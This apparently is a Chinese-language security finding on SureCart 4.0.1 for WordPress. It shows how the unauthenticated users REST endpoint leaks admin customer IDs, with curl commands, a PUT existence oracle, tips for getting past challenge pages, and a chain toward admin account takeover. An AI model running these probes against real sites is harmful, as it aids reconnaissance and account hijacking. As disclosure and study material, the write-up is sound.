# WordPress /wp-json/wp/v2/users 零凭据泄露管理员 SureCart customer_id（sc_customer_ids meta）

## 一句话
WordPress + SureCart 4.0.1 环境下，**零凭据** `GET /wp-json/wp/v2/users` 即返回用户对象的 `meta.sc_customer_ids`（test/live 双 UUID）。该字段正是 SureCart `CustomerPermissionsController::customerIdMatches()` 的判定数据源（`in_array($id, $user->customerIds(), true)`），因此泄露的正是「以 customer_id 为键的访问控制」与 CVE-2026-7655（改邮箱→lostpassword 接管）所缺的**精确寻址键**：把盲打变成可定位。

## 前置条件
1. WordPress + **SureCart 4.0.1**（实测；`< 4.7.0` 均在受影响代际，4.6.3 才补私有字段剥离与 platform-first 同步）。
2. WP REST `/wp/v2/users` **未被安全插件禁用**（不少站会关用户端点，先确认）。
3. 零凭据即可（无需 Cookie / Authorization / X-WP-Nonce）。
4. **必须直连**：`curl -sk --noproxy '*'` + 桌面 Chrome UA。这类目标走平台/本地 mitm 代理常出现 TLS 断连或挑战页，是本类验证第一假阴性来源。
5. 纪律：只读、每端点取 1 页，不批量导出、不写他人数据。

## 一、主判据：匿名读用户列表与单对象
```bash
T=https://<wordpress-host>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C="curl -sk --noproxy '*' -A $UA"

# 1) 列表端点
$C "$T/wp-json/wp/v2/users" -w '\n[%{http_code} %{size_download}]\n'

# 2) 单对象端点（证明不是列表端点偶发，可按 id 稳定复现）
$C "$T/wp-json/wp/v2/users/1" -w '\n[%{http_code} %{size_download}]\n'
```
命中形态（HTTP 200，JSON 数组/对象）：
```json
[{"id":1,"name":"<管理员显示名>","slug":"<slug>","url":"https://<管理员个人站>",
  "meta":{"sc_customer_ids":{"test":"<uuid>","live":"<uuid>"},"default_password_nag":false}}]
```
判据：`meta.sc_customer_ids.test` 与 `.live` 均为 UUID 形态，且**无需任何凭据**。顺带还会泄露管理员显示名、slug、个人站 URL。

## 二、为什么这个值是可寻址键（不是脏数据/残留）
- 4.0.1 `CustomerPermissionsController::customerIdMatches()` 的判据就是 `in_array($id, $user->customerIds(), true)`，其数据源正是 user meta `sc_customer_ids` ⇒ **泄露值与权限判据同源同格式**。
- **存在性 oracle（关键佐证）**：拿本轮自建订阅者会话（`Cookie: wordpress_logged_in_...` + 自建会话的 `X-WP-Nonce`）对泄露的管理员 customer_id 发：
```http
PUT /wp-json/surecart/v1/customers/<admin_customer_id> HTTP/1.1
Host: <wordpress-host>
Cookie: wordpress_logged_in_<hash>=...
X-WP-Nonce: <sc-rest-nonce>
Content-Type: application/json

{"email":"probe@example.com"}
```
三态判读：
| 响应 | 含义 |
|---|---|
| `403 {"code":"rest_forbidden",...}` | **对象真实存在**，被权限层识别后按归属比对拒绝（本条命中） |
| `404` | customer_id 不存在 / 端点不存在 —— 泄露值为脏数据或路径不对 |
| `200` | 直接越权成功（严重度需上调，另立 finding） |

## 三、与 CVE-2026-7655 的关系（定级 medium 的依据）
离线比对 4.0.1 与 4.6.3 发行包源码（零目标流量）：
- **4.0.1** `app/src/Controllers/Rest/CustomerController.php::edit`：在 `parent::edit()` 之前直接 `wp_update_user(['ID'=>$wp_user->ID,'user_email'=>$request['email'],...])`，`user_email` 取**原始请求输入**，未经平台确认。
- **4.6.3** 同文件改为：先 `parent::edit()` 落到平台 → `syncWPUser($customer)` → `current_user_can('edit_sc_customer',$customer->id,[])` → 委托 `UsersService::applyCustomerToWPUser`；注释原文「Platform first — the linked WordPress user is only synced from the response the platform actually accepted, never from raw request input」，并含「never sync email」规则。
- **4.6.3** `User::setCustomerId` 新增占用校验：`findByCustomerId($id)` 命中他人即返 `WP_Error customer_id_in_use`（4.0.1 无）；`findByCustomerId` 由裸 `LIKE` 改为锚定 `s:<len>:"<value>";` 序列化匹配，避免 `cus_ABC` 前缀误配 `cus_ABCDEF`。三者 4.0.1 全存在、4.6.3 全修。
⇒ 根因在本版本成立；**没有该 customer_id 就无法定位管理员的 customer 记录**，有了它暴露面从「盲打」变为「精确寻址」。

## 四、同批实测到的四道闸（如实记录，防止夸大）
| 动作 | 结果 | 结论 |
|---|---|---|
| PUT 自有 customer，email 改为未占用新址 | 生效：`GET /wp-json/wp/v2/users/{自己id}?context=edit` 回显 email 已变、username 未变 | 4.0.1 的 `wp_update_user` 分支真实可达可写 |
| PUT 自有 customer，email 改为他人已占用地址 | `422 {"code":"customer.invalid","additional_errors":[{"code":"customer.email.taken"}]}` | WP `email_exists` 强约束 |
| A 会话 PUT 管理员的 customer_id | `403 rest_forbidden` | 严格 `in_array` 归属比对挡住 |
| A 会话 PUT `/wp-json/wp/v2/users/{id}` 改 `meta.sc_customer_ids` | `403 {"code":"rest_cannot_update"}` | 用户 meta 有独立保护 |
| `POST /wp-json/surecart/v1/checkouts` 带 `"customer":"<admin_cid>"` 字符串 | 200，但响应 `customer=None/customer_id=None` | 字符串不构成客户引用；且 linkNewUser 前置 email_exists 会拦他人邮箱 |

## 五、同版本附带泄露（同一 finding 记录）
`GET /wp-json/surecart/v1/products` 与 `/wp-json/surecart/v1/products/{id}` 匿名同样返回内部字段：`commission_structure`（佣金结构）、`shipping_profile` 内部 UUID、库存量、SKU、`metadata`、weight/tax 配置、`current_release_download` 内部 UUID，以及内嵌的 WordPress post 对象。这是 4.0.1 缺少 4.6.3 才引入的「匿名目录私有字段剥离层」的旁证，可作为版本 <4.6.3 的辅助指纹。

## 六、失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| `000`、TLS EOF、CF 挑战页 | 走了代理；改 `--noproxy '*'` 直连，UA 用桌面 Chrome，必要时换干净出口 |
| `/wp/v2/users` 401/403 `rest_forbidden` | 安全插件禁用用户端点或仅登录可读；试 `/?rest_route=/wp/v2/users`、`?per_page=1`；仍 403 则本条不适用 |
| 200 但用户对象无 `meta` 或无 `sc_customer_ids` | SureCart ≥4.6.3（已剥离）或 meta 未注册；用 `/surecart/v1/products` 是否仍吐 `commission_structure` 辅助判版本 |
| `/wp-json/` 404 | 固定链接未开或 REST 被禁；试 `/?rest_route=/wp/v2/users` |
| 对 customer_id 的 PUT/NOW 返回 404 | customer_id 抄错或已删除；只有 `403 rest_forbidden` 才算「真实存在但无权」 |
| 用户列表只返回 1 条且 id=1 | 正常：单管理员站点；不要误判为接口被裁剪 |

## 七、证伪条件
若 `GET /wp-json/wp/v2/users/1` 不再返回 `meta.sc_customer_ids`，或返回的 customer_id 在 SureCart 侧查询为 404/不存在，则本结论不成立。本轮为 200 + 字面命中，并以「自建用户同结构对照 + 对管理员 id 的 PUT 返回 403 而非 404」双向佐证对象真实存在。

## 八、组合价值（同目标其它条目）
- `surecart-4-0-1-customer-ids-list-authz-bypass-cross-tenant`（列表端点 `customer_ids` 标量绕过）：值无关，可直接跨租户读。
- `surecart-4-0-1-unauth-checkout-confirm-wordpress-session-cve`（未认证建 checkout→confirm 下发 WP 会话）：解决「登录态」来源。
本条解决的是**「打谁」**——把三者串起来才是「枚举→寻址→接管」的完整链路。